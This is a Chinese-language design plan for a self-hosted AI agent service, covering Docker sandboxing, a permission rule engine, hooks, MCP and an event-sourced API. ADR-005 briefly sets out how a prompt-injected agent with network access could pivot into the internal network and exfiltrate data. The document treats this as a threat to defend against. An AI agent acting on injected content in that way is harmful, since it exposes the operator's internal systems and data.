# vanilla-agent 实现规划

> 单一事实来源（source of truth）的实现计划与 TODO 清单。
> 规则（按 CLAUDE.md）：**每个 TODO 项需要单独审批后才能开工**；批准整体计划 ≠ 批准全部 TODO；一次只实现一个 TODO；实现后立即验证并回写状态。
>
> 状态标记：`⬜ 待办` `🔵 进行中` `✅ 完成（含验证）` `⚠️ 受阻`
> 当前进度：**14 / 81 TODO 完成**（r3.15）。**M1 配置层收官**（T1.1–T1.8 全部 ✅）。下一里程碑：M2 数据层（T2.1 起）。（README 索引链接经确认不加）
>
> **r2 变更（2026-11-20）**：skills / tools / subagents / MCP / plugins / permissions / hooks 全部改为**随项目版本管理的配置文件**，不入数据库、不提供服务端修改端点、用户不可改（ADR-015）。里程碑由 13 个增至 14 个（新增 M1 配置层），DB 表由 25 张减至 14 张（删除 11 张配置表）。
>
> **r3 变更（2026-11-20）**：① **开放注册 + 取消 admin 角色** —— `users.role` 删除、无 `/admin/*`、无 `require_admin`；运维动作改走 shell（`SIGHUP` reload、`python -m app.config dump`、`scripts/*.py`），用户侧只留脱敏的 `GET /capabilities`。② **provider 只要 `base_url`/`api_key`/`model_name` + 通用参数，不接 Azure**。③ **凭据只有一把全局 key** ⇒ 新增 `global_hourly_tokens` 账户级熔断与 `sandbox.max_live_containers` 容量护栏（§8.10）。④ 沙箱网络三档可配，**缺省 `none`**；放宽档必须每用户一张自定义网络（跨用户不可达是 T6.4 的验收断言）；`none` 的三条硬要求：镜像预烘焙工具链、网络失败翻译成人话、必须有一条"全程无网冒烟"（§8.4、T6.3/T6.6/T13.7③）。⑤ `session` 授权存活边界维持 thread 内。⑥ 配置变更工作流维持"建议片段"。详见 §13.1 的 D1–D8 追溯表。

---

## 1. 目标与非目标

### 1.1 目标

构建一个 **framework-free**（不引入 LangChain / LlamaIndex / 任何 agent 框架，直接调 provider SDK）的、功能相对完整的 AI agent 服务：

| 能力 | 含义 |
|---|---|
| agent 主循环 | 多轮 tool-use 循环、取消、错误恢复、轮次与预算约束 |
| tools | 声明式工具注册表；内置 read/write/edit/glob/grep/list/bash/http_fetch 等；启用/限额由 `config/tools.yaml` 决定 |
| skills | `config/skills/<slug>/SKILL.md` + frontmatter，progressive disclosure 注入 |
| subagents | `config/agents/<name>.md` 定义，`task` 工具派生子 run，事件回传父流 |
| MCP | 官方 SDK 作 client，stdio + streamable HTTP，server 清单来自 `config/mcp.yaml` |
| plugins | `config/plugins/<name>/` manifest 打包 skills/agents/tools/hooks/mcp，enable/trust 由 `config/plugins.yaml` 声明 |
| permissions | `config/permissions.yaml` 的 allow/ask/deny 规则引擎 + 权限模式（default/plan/acceptEdits/bypass） |
| hooks | `config/hooks.yaml` 声明 PreToolUse/PostToolUse/UserPromptSubmit/Stop/… 的外部命令与进程内 callable |
| human-in-the-loop | 权限审批、`ask_user` 结构化提问、plan 审批；可跨进程重启恢复 |
| 流式输出 | SSE（事件溯源 + `Last-Event-ID` 断线重放） |
| 前端 | React + Next.js：登录、流式对话、工具卡片、审批交互 |

### 1.2 非目标（v1 明确不做，写下来防止范围漂移）

- **不做配置的服务端可写**：没有任何 API 能增删改 skills/tools/agents/MCP/plugins/permissions/hooks；配置变更的唯一路径是改文件 + 代码评审 + reload。因此也**不做管理控制台页面**（原计划里"推到 v1.1"的那批页面，现在直接出局）。
- 不做水平扩展 / 多节点调度（run supervisor 是进程内 asyncio，见 ADR-014）。
- 不做向量记忆 / RAG / 长期 memory 检索。
- 不做 web search 工具（只有 `http_fetch`）。
- 不做 IDE 插件、CLI 客户端、移动端。
- 不做 k8s 部署、不做 sandbox 内 gVisor/Firecracker 级强隔离（接受 runc + cap-drop 的威胁模型，见 §8.4）。
- 不做 plan-mode 下的 git worktree 隔离（subagent 共享 workspace）。
- 不做 per-user 能力定制（不同用户看到不同 tools/skills）；所有用户共享同一份配置快照。

---

## 2. 决策记录（ADR）

| # | 决策 | 理由 / 代价 |
|---|---|---|
| ADR-001 | **OpenAI SDK + Chat Completions API**，不用 Responses API | 循环与工具语义完全自控、可移植。**provider 形态（§13-D1 已决）**：`config/settings.yaml` 只暴露 `base_url` + `api_key`（值经 `${env:OPENAI_API_KEY}` 引用，**全局唯一一把**）+ `model_name` + 通用默认参数（`temperature`/`max_tokens`/`top_p`/超时/重试/`allowed_models`）。**不做 Azure OpenAI 专用分支** —— api-version query、deployment 路由、AAD/Entra token 刷新都不实现；要用 Azure 就前面挂一层 OpenAI-compatible 网关。代价：Azure-only 用户需要自备转换层，我们不承担那部分鉴权复杂度。reasoning item、内置 web search 等同样自己做或不做（不在范围内）。SDK 已在 venv（`openai 3.51`）。 |
| ADR-002 | **事件溯源为核心**：`event_log` 是唯一真相流 | SSE、持久化、HITL 等待、断线重放、subagent 事件转发、trace inspector、调试全部复用同一模型。代价：需要 retention/compact 策略。 |
| ADR-003 | **SQLite + 手写迁移**（stdlib `sqlite3`，不引 Alembic） | WAL + `busy_timeout` + 单写者 executor 足够这个规模。要求 SQLite ≥ 3.37（UPSERT + JSON1），部署环境不满足即 fail fast。**入库的只有运行时事实**（对话、run、事件、工具调用、中断、用量、审计）。 |
| ADR-004 | **多用户 + cookie session + 开放注册，且没有 admin 角色**（用户选定，r3 修订） | `users`/`sessions` 表、HttpOnly `SameSite=Lax` cookie + double-submit CSRF token、口令用 stdlib `hashlib.scrypt`（零依赖、memory-hard）。**`users.role` 取消**：能力全在文件里（ADR-015），应用内不存在"能改配置的角色"，所以 admin 是个空概念 —— 有 shell 的运维才是配置的唯一变更者，那是部署身份不是应用角色。`users.status`(active/disabled) 保留，只由运维 CLI 改（滥用注册时需要能关掉账号）。所有用户**共享同一份能力快照**，隔离的是 thread/消息/用量/workspace。<br>**连带后果（必须正视）**：开放注册 + 沙箱 bash + 只有一把 provider key ⇒ 任何互联网访客注册后就能消耗同一账户的钱与宿主的内存。护栏见 §8.10/§8.11（per-user 预算 + 全局容器上限 + 注册限速），默认值按部署环境的可用内存核定。 |
| ADR-005 | **Docker 沙箱执行**（用户选定） | 每 workspace 一个**长生命周期**容器（保留 cwd/env/已装包等状态），命令走 `docker exec`；`--cap-drop ALL`、`no-new-privileges`、`--memory/--cpus/--pids-limit`、`--tmpfs /tmp`、idle TTL 回收；用 container **label** 而非 name 做重启对账。经 `asyncio` 子进程调 `docker` CLI，**不引入 docker-py**。要求 Docker Engine（支持 user-defined bridge 与 `--internal`）+ cgroup v2，启动探测不满足即 fail fast。<br>**网络（§13-D5 + D8 已决：默认最严）**：`settings.sandbox.network_mode` 三档 —— **`none`（默认，r3 改判：连内部 DNS 都不要，跨用户/网关/metadata 全部物理不可达）** / `internal`（自定义网络加 `--internal`，只能同网内）/ `per_user_bridge`（每用户一张自定义 bridge，可出网；部署者显式改配置 + `kill -HUP` 才生效）。两条验收要求：(1) 绝不用默认 `bridge` 网络 —— 同网段容器互通，会打破跨用户隔离；(2) 网络模式变更 = 配置变更（走文件 + reload），不做运行时协商。<br>**镜像源必须可配置**：不少部署环境需要 mirror 才能拉镜像/装包（dockerd `registry-mirrors`、`PIP_INDEX_URL`、apt mirror、uv `[[index]]`），因此 mirror 走 `settings.sandbox.*` 注入（T6.3），且构建失败的报错必须指名失败的源，而不是只抛 docker 退出码。<br>**缺省 `none` 的设计后果（不是小事，T6.3/T6.6 要落实）**：容器**运行时**完全无网 ⇒ agent 不能 `pip install`/`npm install`/`git clone` 任何东西 ⇒ 沙箱镜像必须**预烘焙**工具链（coreutils/git/rg/jq + 一组常用 Python 包），"加一个依赖"变成"改 Dockerfile + `make sandbox-build`"这一配置级动作。注意 **build 期与运行期是两件事**：`docker build` 走 dockerd 自己的网络，`--network none` 只约束运行期 —— 别把两者混在一条配置里。同时 `none` 下"网络不可达"是**预期行为而非故障**，bash 工具与错误信息必须能把它解释清楚（见 T6.6），否则用户只会看到一堆诡异的 socket 超时。<br>**放宽到出网档的已知代价（写成部署前提，应用层不假装解决）**：沙箱会落在部署环境的同一网段 ⇒ 可达路由器管理页、NAS、内网 HTTP 服务等；配合 prompt injection 即成内网 pivot 与数据外泄通道。云主机还需 route/防火墙挡 `169.254.169.254`。缺省 `none` 就是为了把这条整体移出默认状态；要放宽就是改配置 + `kill -HUP`，即"每一次开网络都是一次有记录的配置变更"。 |
| ADR-006 | **文件工具在 host 侧操作 bind mount 目录** | 与容器 `/work` 是同一份字节，host 侧 realpath 约束即可，比每次 `docker exec cat` 快且好测；bash/脚本类留在容器内。 |
| ADR-007 | **MCP 用官方 `mcp` SDK**（用户选定）+ 自写 adapter | 协议生命周期（initialize / tools·list / tools·call / elicitation / sampling）由成熟实现负责；我们只做 `MCPBridge → ToolRegistry` 的命名与权限映射 `mcp__<server>__<tool>`。**server 清单来自 `config/mcp.yaml`，工具目录只在内存里**（启动时 connect + `tools/list`，不入库）。**依赖与导入面的既定事实**：`mcp` 拉入 `pyjwt[crypto]`→`cryptography`、`cffi`、`sse-starlette`、`python-multipart`、`jsonschema`、`mcp-types` 等（本仓库因此从 37 包增至 61 包）；且 SDK 的 client 包在模块级就 import 了 server 包（`mcp/client/client.py` → `client/_memory.py` → `from mcp.server import Server`），因此任何 client 用法都会把整个 `mcp.server` 代码树载入本进程。**结论**：不使用 server 侧的*功能*，但不要用 import 图去"证明"这一点（该约束不可执行，故不设守卫用例）；口径落在两条可评审的约定上 —— (1) 不实现、不挂载我们自己的 MCP server（真要写时另行评审：那时 `mcp.server.request_state` 的 AESGCM key 才成为我们要管理的密钥），(2) `cryptography` 只作传递依赖，不进 `pyproject` 的直接依赖列表、不被 `app/**` import。 |
| ADR-008 | **Skills / Subagents = Markdown + YAML frontmatter，放在 `config/` 下** | 与 Claude Code 习惯一致，纯文本可版本管理；skill 正文按需注入（progressive disclosure），系统提示只带 name/description/when_to_use。 |
| ADR-009 | **Permissions = 规则引擎（读自 `config/permissions.yaml`）** | pattern grammar `ToolName` / `ToolName(<principal>)`，效果优先级 **deny > ask > allow**（不看特异性），叠加 mode preset 与 tool 的 `read_only`/`destructive` 默认值。授权范围只保留 **`once` / `session`** 两档：`always` 意味着写配置，与 ADR-015 冲突，改为"复制一段建议规则 YAML 供提交评审"。 |
| ADR-010 | **Hooks = 外部命令 + 进程内 callable** | 命令型（stdin JSON、stdout JSON、`exit 2` 即 block）安全面小、可跨语言；callable 型只允许来自 **trusted 插件**（in-process 即 service 权限）。声明来源 `config/hooks.yaml` + 插件 manifest。超时策略可配 `on_timeout: block\|allow`。 |
| ADR-011 | **Plugins = 仓库内资源包 + enable/trust 分离** | manifest 声明 skills/agents/mcp/tools/hooks；`enabled` 控制装配、`trusted` 才允许进程内 Python entry point。两者都写在 `config/plugins.yaml`，**只有改文件（运维/代码评审）能变更** —— r3 起系统里没有 admin 角色，因此 `trusted` 不是"管理员在 UI 里点的勾"，而是一个需要评审的提交内容。reload = 配置快照原子替换，不中断在跑的 run；触发方式是 **SIGHUP 或重启**（不再有 HTTP reload 端点，理由见 §7）。 |
| ADR-012 | **HITL = 统一 `interrupt` 表 + run 状态机** | 权限审批 / `ask_user` / plan 审批 / MCP elicitation 共用一套持久化 + `asyncio.Future` + timeout + 重启后可 resolve 的机制。**中断的事实入库（`interrupt` + `event_log`），中断的效果不入库**（`session` 授权只在进程内 TTL 表）。 |
| ADR-013 | **前端 Next.js（App Router）+ TS + Tailwind，自写 SSE reader**（用户选定 v1 范围：聊天 + 审批） | 需要 POST header（CSRF/session）所以不用原生 `EventSource`，用 `fetch` + `ReadableStream` 自解 SSE 帧；事件类型由后端 pydantic JSON Schema 生成 TS，避免手写漂移。 |
| ADR-014 | **单节点部署** | run 状态在进程内，重启靠 `event_log` + `interrupt` 恢复；跨节点需要外部队列，不在 v1。reload 语义也因此天然是"本进程"。 |
| **ADR-015** | **config-as-code：装配面 = 仓库文件，DB 只存运行时事实，服务端不接受配置写入**（用户选定） | 一句话原则：**"agent 能做什么"进 git，"agent 做了什么"进 SQLite。** 收益：能力变更天然可评审、可回滚、可 diff；启动即可确定完整能力面（skills/tools/MCP/plugins/hooks/permission rules 全在 `ConfigSnapshot` 里），`config-check` 能在 CI 抓到"skill 引用了被关掉的工具"这类错；DB schema 大幅瘦身（25→14 表），去掉自研 at-rest 加密与主密钥管理（注意：`cryptography` 仍经 `mcp→pyjwt[crypto]` 作为**传递依赖**存在，但不再是我们的直接依赖，也不被 `app/**` 使用 —— 见 ADR-007）；不存在"配置被运行时篡改导致提权"的攻击面（除了文件本身）。代价（三条均已确认接受）：改配置要 reload/重启（SIGHUP，见 §7）；无法 per-user 定制；**provider 花费无法按用户区分 —— 只有一把全局 key（§13-D2），所以账户级隔离靠 per-user token 预算兜底（§8.10），不是靠凭据**。**新增的信任边界：`config/` 目录的文件权限**（§8.7）。 |

---

## 3. 架构总览

```
仓库版本管理（运维/评审唯一写入路径）              运行时进程（只读）
┌───────────────────────────────────┐   ┌──────────────────────────────────────────┐
│ config/                           │   │ ConfigLoader → ConfigSnapshot (immutable) │
│   settings.yaml   tools.yaml      │──▶│   version, sources[sha256], 合并后视图     │
│   permissions.yaml hooks.yaml     │   │   ├ ToolRegistry      ├ SkillIndex        │
│   mcp.yaml        plugins.yaml    │   │   ├ AgentIndex        ├ HookBus           │
│   skills/<slug>/SKILL.md          │   │   ├ MCPPlan(+已连工具) ├ PermissionsPolicy│
│   agents/<name>.md                │   │   └ 原子替换；run 持有旧引用 → 不撕裂      │
│   plugins/<name>/.vanilla-plugin/ │   └──────────────────────────────────────────┘
└───────────────────────────────────┘                     ▲ kill -HUP <pid>（运维触发，无 HTTP 端点）

                         ┌────────────────────────── web/ (Next.js) ─────────────────────────┐
                         │  /login  /chat(thread)  [ToolCard] [ApprovalDialog] [TracePanel]  │
                         └───────▲───────────────────────────────────────────┬───────────────┘
                    REST/JSON    │        SSE (event stream, Last-Event-ID)   │ resolve(once/session)
┌────────────────────────────────┴───────────────────────────────────────────▼────────────────────────┐
│ service/ (FastAPI, 单进程 asyncio)                                                                     │
│  api/  auth(register,login) │ threads │ runs │ messages │ stream │ interrupts │ usage │ capabilities │
│    └───────────────────────────────────────┬─────────────────────────────────────────────────────────│
│  agent runtime (RunManager → RunTask)      │                                                         │
│    loop: ContextBuilder(snapshot) → ModelClient → 解析流 → tool_calls?                                 │
│              │                     │             │                                                   │
│              │                     │             ▼                                                   │
│   ┌──────────┴────────┐   ┌────────┴────────┐  ToolDispatcher                                        │
│   │ ContextBuilder    │   │ ModelClient     │   ├ PermissionEngine ← snapshot.permissions            │
│   │  system prompt    │   │  (openai SDK)   │   │   + SessionGrantStore(内存 TTL)                    │
│   │  skills index     │   │  + Scripted fake│   ├ HookBus ← snapshot.hooks                           │
│   │  tool catalog     │   └────────┬────────┘   └ ToolRegistry ← snapshot.tools                      │
│   │  compaction       │            │ deltas                │ results/artifacts                       │
│   └───────────────────┘            ▼                       ▼                                         │
│                             EventRecorder ──→ event_log(SQLite) ──→ EventStream(SSE fan-out)          │
│                                    ▲                                                                │
│                    interrupt 表 ───┘  (awaiting_input；跨重启可 resolve)                               │
│  workspace/ (per-user 目录 + 路径约束)      sandbox/ (docker exec | local | fake)                     │
└──────────┬────────────────────────────────────────────────────────────────────────────┬─────────────┘
           │ SQLite (WAL)：只存运行时事实                                                  │ docker CLI
   ./data/vanilla.db, ./data/artifacts/             container per workspace（默认无网络）
                          -v ./data/workspaces/<user>:/work  --network none（放宽才建 va-net-<user>）
```

主循环不变量（每个都要有对应测试，见 §10）：

1. **单一 writer**：run 的消息与事件只能由该 run 的 task 产生；subagent 事件带 `source_run_id` 汇入父 thread 流。
2. **事件单调递增 seq**：`event_log.id`（全局 rowid，SSE cursor）+ `(run_id, seq)`（run 内有序，重放用）。
3. **可取消**：`cancel_requested` 检查点在每个 await 边界；模型流与 `docker exec` 都要响应 `CancelledError`。
4. **中断不丢状态**：`awaiting_input` 的 run 只依赖 DB 行，进程重启后仍可被 resolve 并继续。
5. **输出不可信**：tool 结果、`http_fetch`、MCP 返回一律标注 untrusted 并做注入加固（§8.5）。
6. **配置快照不可变且被 run 引用**：run 全程使用启动时的 `ConfigSnapshot`；reload 只影响新 run。任何"运行中发现配置不一致"的分支都不存在。
7. **服务端零配置写入**：不存在写 `config/` 的代码路径；进程对 `config/` 只读挂载或属主非服务账号。

---

## 4. 核心契约

> 这些是模块之间的接缝。先定契约、再填实现，保证每个 TODO 可独立验证。

```python
# app/config/snapshot.py —— r2 新增的核心对象
class ConfigIssue(BaseModel):
    level: Literal["error","warning"]
    source: str          # "config/permissions.yaml:41"
    path: str            # "rules[3].effect"
    message: str

class ConfigSnapshot:
    version: int                              # 单调递增，写进 run.params_json 便于复现
    loaded_at: datetime
    sources: list[tuple[str, str /*sha256*/]] # 哪些文件组成了这份配置
    settings: Settings     # provider/model/温度/max_turns/预算/sandbox 限额/default_mode/能力位
    tools: ToolConfig      # 内置工具 enabled + timeout + max_result_bytes + 参数上限
    permissions: PermissionsConfig  # default_mode, rules[], mode preset, policy(禁 bypass 等)
    hooks: HookConfig      # event → matcher → command|python, timeout, on_timeout
    mcp: MCPConfig         # servers[], connect 超时, tool 目录刷新策略
    plugins: PluginsConfig # name/path/enabled/trusted
    skills: SkillIndex     # slug → 元数据 + 正文路径 + 内容 hash
    agents: AgentIndex     # subagent 定义
    issues: list[ConfigIssue]
    def validate(self) -> list[ConfigIssue]: ...   # 收集全部问题，不抛异常（供 CI / config-check）

async def load_config(root: Path) -> ConfigSnapshot        # error 非空则拒绝启动（除非 CONFIG_PERMISSIVE=1）
class ConfigStore:  # 持有当前 snapshot；swap() 先构建+校验新快照，全绿才原子替换；失败保留旧的
    current: ConfigSnapshot
    async def reload(self) -> ReloadReport

# —— 配置文件到资源的贡献关系（合并优先级）——
# settings.yaml 默认  <  plugins/<name>/* 贡献  <  *.local.yaml 覆盖（仅 CONFIG_ALLOW_LOCAL=1）
# permission rules：所有来源并集，deny 永远赢；插件不得声明 bypass，也不得覆写
#   permissions.yaml 里的 policy 段（那是运维声明的硬约束，不存在"运行时管理员"能改它）。
# 同名冲突（skill slug / tool name / mcp server name / hook matcher）→ error，不允许静默覆盖。

# app/agent/events.py —— 事件信封（所有对外流式都用它）
class Event(BaseModel):
    v: Literal[1]
    seq: int                 # run 内单调
    cursor: int              # event_log.id = SSE Last-Event-ID
    ts: datetime
    thread_id: UUID
    run_id: UUID
    source_run_id: UUID | None   # subagent 事件转发时指向子 run
    type: EventType
    payload: dict

class EventType(StrEnum):
    # 值 = SSE 的 `event:` 字段，点分小写，发布后不改名（前端 reducer 按 value 匹配）
    RUN_STARTED = "run.started"
    RUN_STATUS = "run.status"
    RUN_FINISHED = "run.finished"
    RUN_FAILED = "run.failed"
    RUN_CANCELLED = "run.cancelled"
    MESSAGE_STARTED = "message.started"
    TEXT_DELTA = "text.delta"
    THINKING_DELTA = "thinking.delta"
    MESSAGE_COMPLETED = "message.completed"
    TOOL_CALL_STARTED = "tool_call.started"
    TOOL_ARGS_DELTA = "tool_call.args_delta"
    TOOL_CALL_COMPLETED = "tool_call.completed"
    TOOL_CALL_FAILED = "tool_call.failed"
    PERMISSION_REQUESTED = "permission.requested"
    PERMISSION_RESOLVED = "permission.resolved"
    INTERRUPT_RAISED = "interrupt.raised"
    INTERRUPT_RESOLVED = "interrupt.resolved"
    HOOK_STARTED = "hook.started"
    HOOK_FINISHED = "hook.finished"
    HOOK_BLOCKED = "hook.blocked"
    SUBAGENT_STARTED = "subagent.started"
    SUBAGENT_FINISHED = "subagent.finished"
    CONTEXT_COMPACTED = "context.compacted"
    USAGE = "usage"
    ERROR = "error"
    HEARTBEAT = "heartbeat"
# 注 1：不再有 CONFIG_CHANGED 之类事件；reload 由运维经 SIGHUP 触发（无 HTTP 端点，见 §7）。
# 注 2：必须写成 `MEMBER = "value"` 形式 —— T5.3 的 JSON Schema 生成依赖 StrEnum 的 value，
#       裸成员列表（`A, B, C`）在 StrEnum 下不是合法枚举定义，会生成空 union 并让"漂移即失败"崩在这里。

# app/agent/model.py
class ModelClient(Protocol):
    async def stream(self, req: ModelRequest) -> AsyncIterator[ModelEvent]: ...
    # ModelEvent: TextDelta | ReasoningDelta | ToolCallDelta | UsageDelta | Stop(reason)

# app/tools/base.py
@dataclass(frozen=True)
class ToolSpec:
    name: str                      # 全局唯一；mcp/plugin 用命名空间前缀
    description: str
    input_schema: dict             # JSON Schema（发给模型）
    args_model: type[BaseModel]    # host 侧校验
    namespace: Literal["builtin","mcp","plugin"]
    kind: Literal["read","write","exec","network","interactive","agent","meta"]
    read_only: bool
    destructive: bool
    concurrency_safe: bool         # True → 可与其他 safe 工具并行
    timeout_s: float               # 初值来自 ToolConfig，可被 tools.yaml 收紧（不能放宽超过硬上限）
    max_result_bytes: int
    def permission_target(self, args: dict) -> str | None: ...   # 例: "git status", "src/a.py"
    handler: Callable[[ToolContext, dict], Awaitable[ToolResult]]

@dataclass
class ToolResult:
    ok: bool
    content: str | list
    artifact_id: UUID | None
    metadata: dict               # exit_code, duration_ms, truncated, ...

# app/permissions/types.py
Decision = Literal["allow","ask","deny"]
class PermissionResult(BaseModel):
    decision: Decision
    rule: PermissionRuleRef | None   # 指向 config 文件 + 序号，不指向 DB 行
    mode: PermissionMode
    reason: str
    suggested_grant: Literal["once","session"] | None
    suggested_rule_yaml: str | None  # 供人工复制去改 config/permissions.yaml

# app/hooks/types.py
class HookOutcome(BaseModel):     # 单个 hook 的结果
    event: HookEvent
    action: Literal["continue","block","modify","inject"]
    reason: str | None
    updated_input: dict | None
    additional_context: str | None
    stop: bool

# app/sandbox/base.py
class Sandbox(Protocol):
    async def ensure(self, ws: Workspace) -> SandboxInfo          # 建/复用容器
    async def exec(self, ws, *, argv: list[str], cwd: str | None,
                   env: dict[str,str], timeout_s: float) -> ExecResult
    async def release(self, ws) -> None
# 实现：DockerSandbox(生产) / LocalSandbox(仅 dev, 需 ALLOW_LOCAL_SANDBOX=1) / FakeSandbox(测试)

# app/hitl/interrupts.py
class Interrupt(BaseModel):
    id: UUID; run_id: UUID; type: Literal["permission","question","plan_approval","elicitation"]
    prompt: dict            # 前端渲染所需结构化内容
    status: Literal["pending","resolved","expired","cancelled"]
    timeout_at: datetime
async def raise_interrupt(...) -> dict   # 写 DB + 发事件 + await Future；resolve 端点唤醒

# app/permissions/grants.py —— 取代原 DB 规则表
class SessionGrantStore:      # key = (user_id, thread_id, rule_pattern_key) → 过期时间
    """进程内 TTL；重启或 reload 即失效。不落库，因此不存在'运行时写的规则'变成隐式配置。"""
```

---

## 5. 配置文件与目录（r2 新增）

```
config/                              # 随项目提交，服务只读
  settings.yaml                      # provider: base_url / api_key(${env:OPENAI_API_KEY}) / model_name
                                     #   + temperature/max_tokens/top_p/timeout/retries/allowed_models
                                     # limits: max_turns / wall_clock / per_user_daily_tokens /
                                     #   global_hourly_tokens（全局 key 的唯一硬闸门，§8.10）
                                     # sandbox: memory/cpus/pids_limit, network_mode(**none 默认**|
                                     #   internal|per_user_bridge), max_live_containers, idle_ttl_s,
                                     #   pip_index_url/apt_mirror（仅 build 期与开了网络时才用）
                                     # registration: open(bool) / per_ip_rate / per_ip_daily
                                     # permissions: default_mode / allowed_modes
  tools.yaml                         # 内置工具 enabled、timeout_s、max_result_bytes、参数上限、
                                     #   http_fetch 域名 allowlist、bash 硬超时
  permissions.yaml                   # default_mode + policy(disallow_bypass) + mode preset 覆写 +
                                     #   rules: [{effect, pattern, note?, source?}]
  hooks.yaml                         # hooks: [{event, matcher, kind: command|python, target,
                                     #           timeout_ms, on_timeout, enabled}]
  mcp.yaml                           # servers: [{name, transport, command/args/env, url/headers,
                                     #           requires_approval, enabled, connect_timeout_s}]
  plugins.yaml                       # plugins: [{name, path, enabled, trusted}]
  skills/<slug>/SKILL.md             # frontmatter(name/description/when_to_use/allowed_tools/model/version) + 正文
  skills/<slug>/*.{md,py,sh}         # 附属资源，只读挂载给 agent
  agents/<name>.md                   # frontmatter(name/description/tools/exclude_tools/model/max_turns/
                                     #            permission_mode/timeout_s) + 系统提示正文
  plugins/<name>/.vanilla-plugin/plugin.json   # {name,version,min_service_version,skills[],agents[],
                                     #            mcpServers[],hooks[],tools[],pythonEntryPoints[]}
  plugins/<name>/{skills,agents,hooks,mcp}/...  # 插件贡献的资源
  *.local.yaml                       # 可选的本地部署覆盖（可能含明文 secret），不入库；
                                     #   仅当 CONFIG_ALLOW_LOCAL=1 生效（.gitignore 已覆盖，T0.1a）
```

- **`${env:VAR}` 展开**：`mcp.yaml`/`hooks.yaml`/`plugins.yaml` 里的 secret、path 一律用环境变量引用；配置文件**不得含明文密钥**，`make config-check` 有一条扫描规则（正则命中 `sk-` / PEM header / 长 base64 → error）。
- **路径全部相对仓库根**解析，禁止 `..` 越出 `config/`（skill 附属文件、hook 脚本、插件目录都受此约束）。
- `config/README.md` 说明每个文件职责 + 一次"新增能力"的完整改动清单（改哪几个文件、如何自检）。

---

## 6. 数据模型（SQLite）

`PRAGMA journal_mode=WAL; PRAGMA foreign_keys=ON; PRAGMA busy_timeout=5000;`
`schema_version(version, applied_at, name)` + `service/app/db/migrations/NNNN_*.sql` 顺序执行。

**只存运行时事实。** 相比 r1 删除：`permission_rule` `skill` `subagent_def` `mcp_server` `mcp_tool` `plugin` `plugin_resource` `hook` `secret` `settings` `sandbox_release`（r1 共 25 张 → 删 11 张 → 下表 14 张，已逐行核对）。

| 表 | 关键列 | 说明 |
|---|---|---|
| `users` | id, email UQ, pw_hash, pw_alg, **status(active/disabled)**, max_concurrent_runs, daily_token_budget, created_at, last_login_at, register_ip | 多用户根。**无 `role` 列**（ADR-004：没有 admin 角色）。配额列在注册时从 `settings.yaml` 默认值落库，之后只能由 `scripts/set_user_quota.py` / `scripts/disable_user.py` CLI 改（无 HTTP 端点） |
| `sessions` | id, user_id FK, token_hash UQ, expires_at, last_seen_at, user_agent, ip | cookie 存原始 token，DB 只存 sha256 |
| `workspace` | id, user_id FK UQ, root_path, container_ref, container_state, idle_deadline, created_at | 沙箱运行态；限额/网络模式来自 `settings.yaml` |
| `thread` | id, user_id, workspace_id, title, model, temperature, permission_mode, status, created_at, updated_at, archived_at, last_run_id | `model`/`permission_mode` 是会话运行参数，写入前必须校验 ∈ snapshot.allowed_* |
| `message` | id, thread_id, seq UQ(thread), role, run_id, created_at | 顺序由 seq 保证 |
| `message_part` | id, message_id, type(text/tool_call/tool_result/thinking/image/file), body_json, artifact_id | part 化便于回放渲染 |
| `run` | id, thread_id, user_id, parent_run_id, agent_name, status, model, turn_count, max_turns, started_at, finished_at, error_code, in_tok, out_tok, cache_read_tok, cost_usd, cancel_requested, **config_version**, params_json | `config_version` 让"这轮用的哪套能力"可复现 |
| `event_log` | id INTEGER PK AUTOINCREMENT(cursor), run_id, thread_id, seq, ts, type, payload_json, source_run_id, visibility(ui/internal) | 真相流；retention 可裁剪 |
| `tool_call` | id, run_id, call_id, tool_name, namespace, kind, args_json, status, started_at, finished_at, duration_ms, exit_code, artifact_id, permission_effect, **rule_source**(file:line, 非 FK), **grant_scope**(once/session/none), error_message | 审计 + trace；`rule_source` 只作证据，不指回可写规则行 |
| `interrupt` | id, run_id, tool_call_id, type, prompt_json, status, response_json, created_at, timeout_at, resolved_at, resolver_user_id | 所有 HITL（含权限）统一；**效果不落库**（session grant 在内存） |
| `artifact` | id, sha256 UQ, kind(tool_output/file/compact_summary), media_type, size, storage(path/blob), path, created_by_run_id | 大输出落盘 + 去重 |
| `usage` | id, user_id, run_id, thread_id, model, in_tok, out_tok, cache_read_tok, cache_write_tok, cost_usd, tool_calls, created_at | 配额与看板 |
| `compaction` | id, thread_id, run_id, from_seq, to_seq, summary_artifact_id, tokens_before, tokens_after | 上下文压缩记录 |
| `audit_log` | id, user_id, ts, action, target, detail_json, ip | 登录/登出、grant=session、审批决定、reload、config-check 失败 |

---

## 7. HTTP API 与 SSE 协议

前缀 `/api/v1`。**鉴权豁免是显式白名单，不是路径前缀** —— 免 session 的端点只有：`POST /auth/login`、`POST /auth/register`（**开放注册**，受 per-IP 限速；可用 `settings.registration.open=false` 关闭）、`GET /healthz`。其余全部要求 session cookie，**包括 `/auth/me`、`POST /auth/logout`、`POST /auth/password`**（改密码必须有已认证 principal，绝不接受 body 里的 email 作为身份来源）。

**没有 `/admin/*`，没有 `require_admin`**（§13-D3：无 admin 角色）。运维动作全部走 shell：`python -m app.config dump`（完整诊断视图）、`kill -HUP <pid>`（reload）、`scripts/{list_users,set_user_quota,disable_user}.py`。两个刻意的取舍：

- **配置 reload 不是 HTTP 端点**。开放注册 ⇒ 任何互联网访客都能注册；若 reload 可被任意登录用户触发，就等于把"全局能力快照替换"变成 DoS/churn 面（且能探测出配置文件的抖动时机）。SIGHUP 只对有进程所有权的人有效，天然对齐 ADR-015 的"变更者是运维"。
- **完整能力面不再通过 HTTP 暴露**。`GET /config/report`（来源 sha256、hook matcher、MCP command/args/env 名、plugin 路径）挪到 CLI；用户侧只留 `GET /capabilities` —— 我能调用什么（名称 + 描述），而不是"这套系统怎么搭起来的"。给开放注册用户一张攻击目标地图没有好处。

| 方法 | 路径 | 说明 |
|---|---|---|
| POST | `/auth/register` `/auth/login` `/auth/logout` `/auth/password` | register 开放（无邀请码、无首账号特权），per-IP 限速 + 每日配额；`status` 仅运维 CLI 可改 |
| GET | `/auth/me` | 当前用户 + 能力位 |
| POST | `/threads` | 建 thread（`model`/`permission_mode` 需在 snapshot 允许集合内） |
| GET | `/threads` `/threads/{id}` `/threads/{id}/messages` | 列表（游标分页）/详情/历史 |
| POST | `/threads/{id}/messages` | `{content, attachments, client_msg_id}` → **202 + `{run_id}`** |
| GET | `/threads/{id}/stream?run_id=` | **SSE**：`event:` / `id: <cursor>` / `data: <Event JSON>` |
